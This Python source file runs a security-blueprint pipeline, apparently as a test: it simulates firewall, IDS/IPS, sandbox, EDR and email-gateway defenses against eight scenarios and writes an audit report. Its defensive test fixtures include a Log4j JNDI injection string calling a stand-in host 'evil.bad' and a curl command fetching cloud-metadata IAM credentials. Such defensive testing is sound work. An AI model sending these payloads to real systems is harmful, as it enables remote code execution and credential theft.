"""End-to-end Blueprint Runner: policy audit, diagram generation, attack simulation, and report output."""

from __future__ import annotations

import json
from dataclasses import asdict
from pathlib import Path
from typing import Any

from src.config import CONFIG_DIR, DIAGRAM_DIR, REPORT_DIR, BlueprintBundle, load_blueprint_bundle
from src.diagram_generator import generate_all_diagrams
from src.firewall import PacketContext, PolicyAuditReport, StatefulL7Firewall
from src.ids_ips import HybridIDSIPSManager, TelemetryEvent
from src.malware_defense import (
    EmailSubmission,
    EndpointEDR,
    EndpointExecutionEvent,
    SecureEmailGateway,
    ZeroDaySandbox,
)


def run_defense_simulation(bundle: BlueprintBundle) -> dict[str, Any]:
    """Execute legitimate flows and multi-stage attack scenarios across all defense layers."""
    firewall = StatefulL7Firewall(bundle.firewall, bundle.topology)
    ids_manager = HybridIDSIPSManager(bundle.ids)
    sandbox = ZeroDaySandbox()
    edr = EndpointEDR()
    seg = SecureEmailGateway(sandbox=sandbox, edr=edr, firewall=firewall)

    scenarios: list[dict[str, Any]] = []

    # 1. Legitimate Public HTTPS -> DMZ WAF -> Internal App mTLS
    fw_ext_ok = firewall.evaluate(
        PacketContext(
            source_ip="203.0.113.25",
            dest_ip="10.10.10.10",
            source_zone="external",
            dest_zone="onprem_dmz",
            protocol="TCP",
            dest_port=443,
            connection_state="NEW",
            app_id="https-tls1.3",
            http_method="GET",
            uri_path="/api/v1/portal",
        )
    )
    fw_est_ok = firewall.evaluate(
        PacketContext(
            source_ip="10.10.10.10",
            dest_ip="203.0.113.25",
            source_zone="onprem_dmz",
            dest_zone="external",
            protocol="TCP",
            dest_port=443,
            connection_state="ESTABLISHED",
        )
    )
    scenarios.append(
        {
            "id": "SIM-01",
            "name": "Legitimate HTTPS Public -> DMZ WAF & Stateful Return",
            "expected_outcome": "ALLOW",
            "actual_outcome": "ALLOW" if fw_ext_ok.action == "ALLOW" and fw_est_ok.action == "ALLOW" else "DENY",
            "passed": fw_ext_ok.action == "ALLOW" and fw_est_ok.action == "ALLOW",
            "details": f"NEW={fw_ext_ok.matched_rule_id}, RETURN={fw_est_ok.matched_rule_id}",
        }
    )

    # 2. DMZ Web Exploit (Log4j JNDI / SQLi) caught by L7 WAF + Inline NIPS
    sqli_pkt = PacketContext(
        source_ip="198.51.100.77",
        dest_ip="10.10.10.10",
        source_zone="external",
        dest_zone="onprem_dmz",
        protocol="TCP",
        dest_port=443,
        app_id="https-tls1.3",
        http_method="POST",
        uri_path="/login?user=${jndi:ldap://evil.bad/a}",
    )
    fw_sqli = firewall.evaluate(sqli_pkt)
    ids_sqli = ids_manager.inspect_event(
        TelemetryEvent(
            event_id="EVT-02",
            zone="onprem_dmz",
            source_ip="198.51.100.77",
            host_id="dmz-waf-01",
            payload_or_behavior="POST /login ${jndi:ldap://evil.bad/a}",
            channel="network",
        )
    )
    scenarios.append(
        {
            "id": "SIM-02",
            "name": "External RCE/Log4j Probe Against DMZ Reverse Proxy",
            "expected_outcome": "BLOCKED",
            "actual_outcome": "BLOCKED" if fw_sqli.action == "DENY" and ids_sqli.blocked else "ALLOWED",
            "passed": fw_sqli.action == "DENY" and ids_sqli.blocked,
            "details": f"FW={fw_sqli.matched_rule_id} ({fw_sqli.reason}); NIPS alerts={len(ids_sqli.alerts)}",
        }
    )

    # 3. Zero-Day Phishing Email -> SEG + Sandbox Detonation -> Automated IOC Push to Firewall & EDR
    zero_day_hash = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
    email_res = seg.process_email(
        EmailSubmission(
            sender_domain="partner-invoice.example",
            recipient="finance@enterprise.local",
            spf_pass=True,
            dkim_pass=True,
            dmarc_aligned=True,
            attachment_name="Q4_Invoice_Update.xlsm",
            attachment_sha256=zero_day_hash,
            attachment_behaviors=["powershell_encoded_download", "c2_http_beacon"],
            embedded_c2_ip="198.51.100.250",
            embedded_c2_domain="c2-drop-zeroday.bad",
            contains_macros=True,
        )
    )
    # Verify closed-loop IOC propagation stops subsequent DNS lookup AND USB/side-loaded execution on endpoint
    dns_sinkhole = firewall.evaluate(
        PacketContext(
            source_ip="10.10.10.40",
            dest_ip="8.8.8.8",
            source_zone="onprem_dmz",
            dest_zone="external",
            protocol="UDP",
            dest_port=53,
            app_id="dns-dnssec",
            dns_query="c2-drop-zeroday.bad",
        )
    )
    edr_hash_block = edr.inspect_execution(
        EndpointExecutionEvent(
            host_id="wks-fin-04",
            file_sha256=zero_day_hash,
            process_name="invoice_dropper.exe",
        )
    )
    passed_sim03 = (
        email_res.disposition == "QUARANTINED_MALWARE"
        and email_res.iocs_propagated
        and dns_sinkhole.action == "DENY"
        and edr_hash_block.action == "BLOCK_AND_QUARANTINE_FILE"
    )
    scenarios.append(
        {
            "id": "SIM-03",
            "name": "Zero-Day Phishing Detonation & Closed-Loop IOC Propagation",
            "expected_outcome": "QUARANTINED_AND_PROPAGATED",
            "actual_outcome": email_res.disposition,
            "passed": passed_sim03,
            "details": (
                f"SEG={email_res.disposition}; DNS={dns_sinkhole.matched_rule_id}; "
                f"EDR={edr_hash_block.action}"
            ),
        }
    )

    # 4. Internal Workstation Lateral Movement (SMB 445) + Direct DB Attack (5432)
    fw_smb = firewall.evaluate(
        PacketContext(
            source_ip="10.20.10.15",
            dest_ip="10.20.10.22",
            source_zone="onprem_users",
            dest_zone="onprem_users",
            protocol="TCP",
            dest_port=445,
        )
    )
    fw_db = firewall.evaluate(
        PacketContext(
            source_ip="10.20.10.15",
            dest_ip="10.20.20.100",
            source_zone="onprem_users",
            dest_zone="onprem_app_db",
            protocol="TCP",
            dest_port=5432,
        )
    )
    ids_lateral = ids_manager.inspect_event(
        TelemetryEvent(
            event_id="EVT-04",
            zone="onprem_app_db",
            source_ip="10.20.10.15",
            host_id="core-switch-tap",
            payload_or_behavior="smb_psexec_lateral sweep against 10.20.20.100",
            channel="network",
        )
    )
    scenarios.append(
        {
            "id": "SIM-04",
            "name": "Internal Lateral Movement (SMB/445) & Direct DB Bypass",
            "expected_outcome": "BLOCKED",
            "actual_outcome": "BLOCKED" if (fw_smb.action == "DENY" and fw_db.action == "DENY") else "ALLOWED",
            "passed": fw_smb.action == "DENY" and fw_db.action == "DENY" and ids_lateral.blocked,
            "details": f"SMB={fw_smb.matched_rule_id}, DB={fw_db.matched_rule_id}, Core-NIDS={ids_lateral.alerts[0].sensor_id}",
        }
    )

    # 5. Hybrid Cross-Boundary Attack vs Legitimate On-Prem App -> Cloud App mTLS
    fw_hyb_legit = firewall.evaluate(
        PacketContext(
            source_ip="10.20.20.20",
            dest_ip="10.200.2.20",
            source_zone="onprem_app_db",
            dest_zone="cloud_private_app",
            protocol="TCP",
            dest_port=8443,
            app_id="grpc-mtls-hybrid",
            tls_mtls_verified=True,
        )
    )
    fw_hyb_attack = firewall.evaluate(
        PacketContext(
            source_ip="10.20.10.15",
            dest_ip="10.200.3.10",
            source_zone="onprem_users",
            dest_zone="cloud_isolated_data",
            protocol="TCP",
            dest_port=5432,
        )
    )
    scenarios.append(
        {
            "id": "SIM-05",
            "name": "Hybrid VPN Boundary: Legit App mTLS vs Workstation->Cloud Data Attack",
            "expected_outcome": "LEGIT_ALLOW_ATTACK_DENY",
            "actual_outcome": f"{fw_hyb_legit.action}_{fw_hyb_attack.action}",
            "passed": fw_hyb_legit.action == "ALLOW" and fw_hyb_attack.action == "DENY",
            "details": f"Legit={fw_hyb_legit.matched_rule_id}, Attack={fw_hyb_attack.matched_rule_id}",
        }
    )

    # 6. Cloud Metadata SSRF Attempt (169.254.169.254) caught by Cloud SG + Cloud Inspection NIPS + eBPF HIDS
    fw_ssrf = firewall.evaluate(
        PacketContext(
            source_ip="10.200.2.20",
            dest_ip="169.254.169.254",
            source_zone="cloud_private_app",
            dest_zone="external",
            protocol="TCP",
            dest_port=80,
        )
    )
    ids_ssrf = ids_manager.inspect_event(
        TelemetryEvent(
            event_id="EVT-06",
            zone="cloud_private_app",
            source_ip="10.200.2.20",
            host_id="eks-api-pod-07",
            payload_or_behavior="curl http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            channel="host",
            is_encrypted_tls=True,
        )
    )
    scenarios.append(
        {
            "id": "SIM-06",
            "name": "Cloud IMDSv1 SSRF Credential Theft Attempt",
            "expected_outcome": "BLOCKED",
            "actual_outcome": "BLOCKED" if fw_ssrf.action == "DENY" and ids_ssrf.blocked else "ALLOWED",
            "passed": fw_ssrf.action == "DENY" and ids_ssrf.blocked,
            "details": f"FW={fw_ssrf.matched_rule_id}; Cloud-HIDS={ids_ssrf.alerts[0].sensor_id}",
        }
    )

    # 7. Cloud Isolated Data Egress Block + Legit Private App -> RDS 5432 mTLS
    fw_rds_legit = firewall.evaluate(
        PacketContext(
            source_ip="10.200.2.20",
            dest_ip="10.200.3.10",
            source_zone="cloud_private_app",
            dest_zone="cloud_isolated_data",
            protocol="TCP",
            dest_port=5432,
            app_id="postgres-tls-privatelink",
            tls_mtls_verified=True,
        )
    )
    fw_exfil_deny = firewall.evaluate(
        PacketContext(
            source_ip="10.200.3.10",
            dest_ip="198.51.100.88",
            source_zone="cloud_isolated_data",
            dest_zone="external",
            protocol="TCP",
            dest_port=443,
        )
    )
    scenarios.append(
        {
            "id": "SIM-07",
            "name": "Cloud Data Tier: Legit RDS mTLS vs Unauthorized Internet Exfiltration",
            "expected_outcome": "LEGIT_ALLOW_EXFIL_DENY",
            "actual_outcome": f"{fw_rds_legit.action}_{fw_exfil_deny.action}",
            "passed": fw_rds_legit.action == "ALLOW" and fw_exfil_deny.action == "DENY",
            "details": f"RDS={fw_rds_legit.matched_rule_id}, Exfil={fw_exfil_deny.matched_rule_id}",
        }
    )

    # 8. Endpoint Ransomware Behavior -> Behavioral EDR Host Quarantine + HIDS LSASS Alert
    edr_ransom = edr.inspect_execution(
        EndpointExecutionEvent(
            host_id="wks-eng-19",
            file_sha256="111122223333444455556666777788889999aaaabbbbccccddddeeeeffff0000",
            process_name="svchost_spoof.exe",
            behaviors=["shadow_copy_delete", "mass_file_entropy_encrypt"],
        )
    )
    ids_lsass = ids_manager.inspect_event(
        TelemetryEvent(
            event_id="EVT-08",
            zone="onprem_users",
            source_ip="10.20.10.19",
            host_id="wks-eng-19",
            payload_or_behavior="powershell_enc_lsass dump attempted",
            channel="host",
            is_encrypted_tls=True,
        )
    )
    scenarios.append(
        {
            "id": "SIM-08",
            "name": "Endpoint Ransomware & LSASS Credential Dump Containment",
            "expected_outcome": "HOST_ISOLATED",
            "actual_outcome": edr_ransom.action,
            "passed": edr_ransom.host_isolated and ids_lsass.quarantined_host == "wks-eng-19",
            "details": f"EDR={edr_ransom.action}; HIDS_Quarantine={ids_lsass.quarantined_host}",
        }
    )

    return {
        "total_scenarios": len(scenarios),
        "passed_scenarios": sum(1 for s in scenarios if s["passed"]),
        "scenarios": scenarios,
    }


def render_audit_markdown(
    bundle: BlueprintBundle,
    audit: PolicyAuditReport,
    sim_results: dict[str, Any],
) -> str:
    """Render a structured Markdown blueprint audit & architecture report."""
    lines: list[str] = [
        f"# {bundle.topology.organization} — Layered Defense Blueprint Audit Report",
        "",
        "## 1. Network Topology & Trust Zones",
        "",
        "| Zone ID | Zone Name | Environment | CIDR | Trust Level | Key Components |",
        "|---|---|---|---|---|---|",
    ]
    for z in bundle.topology.zones:
        comps = ", ".join(z.components)
        lines.append(f"| `{z.id}` | {z.name} | `{z.environment}` | `{z.cidr}` | `{z.trust_level}` | {comps} |")

    lines.extend(
        [
            "",
            "## 2. Firewall Ruleset Matrix (Stateful + L7 Inspection)",
            "",
            f"- **Default Policy**: `{bundle.firewall.default_policy}`",
            f"- **Stateful Inspection**: `enabled={bundle.firewall.stateful_inspection.enabled}`, "
            f"`drop_invalid={bundle.firewall.stateful_inspection.drop_invalid_state}`",
            f"- **Policy Audit**: `{audit.total_rules}` rules across `{len(audit.rules_by_boundary)}` boundaries; "
            f"shadowed rules=`{len(audit.shadowed_rules)}`; uncovered boundaries=`{len(audit.uncovered_boundaries)}`.",
            "",
            "| Rule ID | Boundary | Source -> Dest | Proto/Ports | Action | L7 App-ID & Filtering | Rationale |",
            "|---|---|---|---|---|---|---|",
        ]
    )
    for r in sorted(bundle.firewall.rules, key=lambda x: x.priority):
        ports = ",".join(str(p) for p in r.dest_ports) if r.dest_ports else "ANY"
        app_id = r.app_layer_profile.get("app_id", "any")
        lines.append(
            f"| `{r.id}` | `{r.boundary}` | `{r.source_zone}` (`{r.source_cidr}`) -> `{r.dest_zone}` (`{r.dest_cidr}`) "
            f"| `{r.protocol}/{ports}` | **{r.action}** | `{app_id}` | {r.rationale} |"
        )

    lines.extend(
        [
            "",
            "## 3. Hybrid IDS/IPS Deployment & Placement Justification",
            "",
            "| Sensor ID | Type | Mode | Placement Zone | Location | Compensated By |",
            "|---|---|---|---|---|---|",
        ]
    )
    for s in bundle.ids.sensors:
        comps = ", ".join(f"`{c}`" for c in s.limitations_compensated_by) or "None"
        lines.append(f"| `{s.id}` | **{s.sensor_type}** | `{s.mode}` | `{s.placement_zone}` | {s.location} | {comps} |")

    lines.extend(["", "### Sensor Placement Rationale", ""])
    for s in bundle.ids.sensors:
        lines.append(f"- **`{s.id}` ({s.name})**: {s.justification.strip()}")

    lines.extend(
        [
            "",
            "## 4. Malware Defense Strategy (Endpoint + Email + Zero-Day Sandbox)",
            "",
            "1. **Email Filtering (DMZ SEG)**: Enforces SPF/DKIM/DMARC `p=reject`, blocks risky executable/script extensions, "
            "performs URL time-of-click rewriting, and runs Content Disarm & Reconstruction (CDR) to strip active macros.",
            "2. **Zero-Day Sandboxing (SOC VLAN 40)**: Unknown attachments and carved files detonate in an isolated chamber "
            "scoring behavioral indicators (LSASS access, shadow-copy deletion, C2 beaconing). Malicious verdicts trigger "
            "automated STIX IOC propagation to Firewall DNS sinkhole, IP blocklists, and Endpoint EDR.",
            "3. **Endpoint Protection (NGAV + EDR)**: Combines pre-execution ML/hash blocking, AMSI script inspection, "
            "and automated SOAR host isolation on ransomware/credential-dumping behaviors.",
            "",
            "## 5. Risk Assessment Table",
            "",
            "| Risk ID | Specific Threat | MITRE ATT&CK | Likelihood | Impact | Blueprint Mitigation Controls | Residual Risk |",
            "|---|---|---|---|---|---|---|",
        ]
    )
    for risk in bundle.risks.risk_register:
        controls = " <br> ".join(risk.mitigation_controls)
        lines.append(
            f"| `{risk.id}` | {risk.threat} | `{risk.mitre_attack}` | **{risk.likelihood}** | **{risk.impact}** "
            f"| {controls} | **{risk.residual_risk}** |"
        )

    lines.extend(
        [
            "",
            "## 6. Automated Defense Simulation Results",
            "",
            f"- **Scenarios Passed**: `{sim_results['passed_scenarios']} / {sim_results['total_scenarios']}`",
            "",
            "| Scenario ID | Test Case | Expected | Actual | Status | Telemetry Details |",
            "|---|---|---|---|---|---|",
        ]
    )
    for sc in sim_results["scenarios"]:
        status = "PASS" if sc["passed"] else "FAIL"
        lines.append(
            f"| `{sc['id']}` | {sc['name']} | `{sc['expected_outcome']}` | `{sc['actual_outcome']}` "
            f"| **{status}** | {sc['details']} |"
        )

    return "\n".join(lines) + "\n"


def run_pipeline(
    config_dir: Path = CONFIG_DIR,
    diagram_dir: Path = DIAGRAM_DIR,
    report_dir: Path = REPORT_DIR,
) -> dict[str, Any]:
    """Execute validation, diagram generation, simulation, and reporting."""
    bundle = load_blueprint_bundle(config_dir)
    firewall = StatefulL7Firewall(bundle.firewall, bundle.topology)
    audit = firewall.audit_rules()
    if not audit.is_clean:
        raise RuntimeError(
            f"Firewall policy audit failed: shadowed={audit.shadowed_rules}, "
            f"uncovered={audit.uncovered_boundaries}"
        )

    drawio_path, png_path = generate_all_diagrams(bundle, diagram_dir)
    sim_results = run_defense_simulation(bundle)

    report_dir.mkdir(parents=True, exist_ok=True)
    sim_json_path = report_dir / "simulation_results.json"
    audit_md_path = report_dir / "blueprint_audit.md"

    payload = {
        "audit": asdict(audit),
        "simulation": sim_results,
        "artifacts": {
            "drawio_diagram": str(drawio_path),
            "png_diagram": str(png_path),
            "audit_markdown": str(audit_md_path),
        },
    }
    sim_json_path.write_text(json.dumps(payload, indent=2), encoding="utf-8")
    audit_md_path.write_text(render_audit_markdown(bundle, audit, sim_results), encoding="utf-8")
    return payload


if __name__ == "__main__":
    result = run_pipeline()
    sim = result["simulation"]
    print(f"Blueprint pipeline complete: {sim['passed_scenarios']}/{sim['total_scenarios']} scenarios passed.")
